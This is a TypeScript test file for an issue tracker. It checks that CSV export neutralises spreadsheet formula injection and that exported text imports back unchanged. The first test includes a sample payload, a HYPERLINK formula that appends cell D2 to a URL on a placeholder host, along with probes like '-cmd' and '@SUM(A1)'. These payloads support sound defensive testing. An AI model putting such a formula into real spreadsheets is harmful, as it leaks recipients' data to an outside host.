import { describe, it } from 'bun:test';
import assert from 'node:assert/strict';
import { seedDemoDataIfEmpty } from '../../db/seed.ts';
import * as csvImportRoute from '../../routes/api/projects/[key]/import/csv.ts';
import * as projectIssuesRoute from '../../routes/api/projects/[key]/issues/index.ts';
import { csvEscape, csvUnguard } from '../../server/http.ts';
import type { Env } from '../../server/types.ts';
import { createMemoryDb, issueApiKey } from '../helpers/memory-db.ts';
import { createRouteApp } from '../helpers/route-app.ts';

describe('CSV cells', () => {
  it('neutralizes text a spreadsheet would run as a formula, and leaves numbers alone', () => {
    assert.equal(csvEscape('=HYPERLINK("https://x.example/?"&D2,"details")'), `"'=HYPERLINK(""https://x.example/?""&D2,""details"")"`);
    for (const text of ['+1+1', '-cmd', '-5a', '-', '-1e5', '@SUM(A1)', '\tx']) assert.equal(csvEscape(text), `'${text}`);
    assert.equal(csvEscape('\rx'), `"'\rx"`);
    for (const value of ['-5', '+1', '-5.5', -3, '普通の件名']) assert.equal(csvEscape(value), String(value));
  });

  it('reads every exported text back as it was written', () => {
    for (const text of ['=1+1', "'=1+1", "''-x", "'plain", '-5', "'-5"]) assert.equal(csvUnguard(csvEscape(text)), text);
  });
});

describe('a Tasklog CSV read back by the CSV import', () => {
  it('gets text that starts like a formula back as it was written', async () => {
    const { DB, sqlite } = createMemoryDb();
    await seedDemoDataIfEmpty({ DB });
    const app = createRouteApp({ DB } as unknown as Env, {
      '/api/projects/:key/issues': projectIssuesRoute,
      '/api/projects/:key/import/csv': csvImportRoute,
    });
    const admin = {
      'X-API-Key': issueApiKey(sqlite, (sqlite.prepare("SELECT id FROM users WHERE user_id = 'admin'").get() as { id: number }).id),
    };
    for (const body of [{ summary: '=1+1 ではない件名', description: '- 箇条書き\n- 二つ目' }, { summary: '-5' }]) {
      const created = await app.request('/api/projects/TASK/issues', { method: 'POST', headers: admin, body });
      assert.equal(created.status, 201);
    }
    const exported = await app.request('/api/projects/TASK/issues?format=csv', { headers: admin });
    assert.ok(String(exported.data).includes("'=1+1"));
    assert.ok(!String(exported.data).includes("'-5"));
    const imported = await app.request('/api/projects/WEB/import/csv', { method: 'POST', headers: admin, body: { csv: exported.data } });
    assert.equal(imported.status, 201, JSON.stringify(imported.data));
    const rows = sqlite
      .prepare(
        "SELECT i.summary, i.description FROM issues i JOIN projects p ON p.id = i.project_id WHERE p.project_key = 'WEB' AND i.summary IN ('-5', '=1+1 ではない件名') ORDER BY i.summary"
      )
      .all();
    assert.deepEqual(
      rows.map((row) => ({ ...row })),
      [
        { summary: '-5', description: '' },
        { summary: '=1+1 ではない件名', description: '- 箇条書き\n- 二つ目' },
      ]
    );
    assert.equal(csvUnguard("'plain"), "'plain");
  });
});
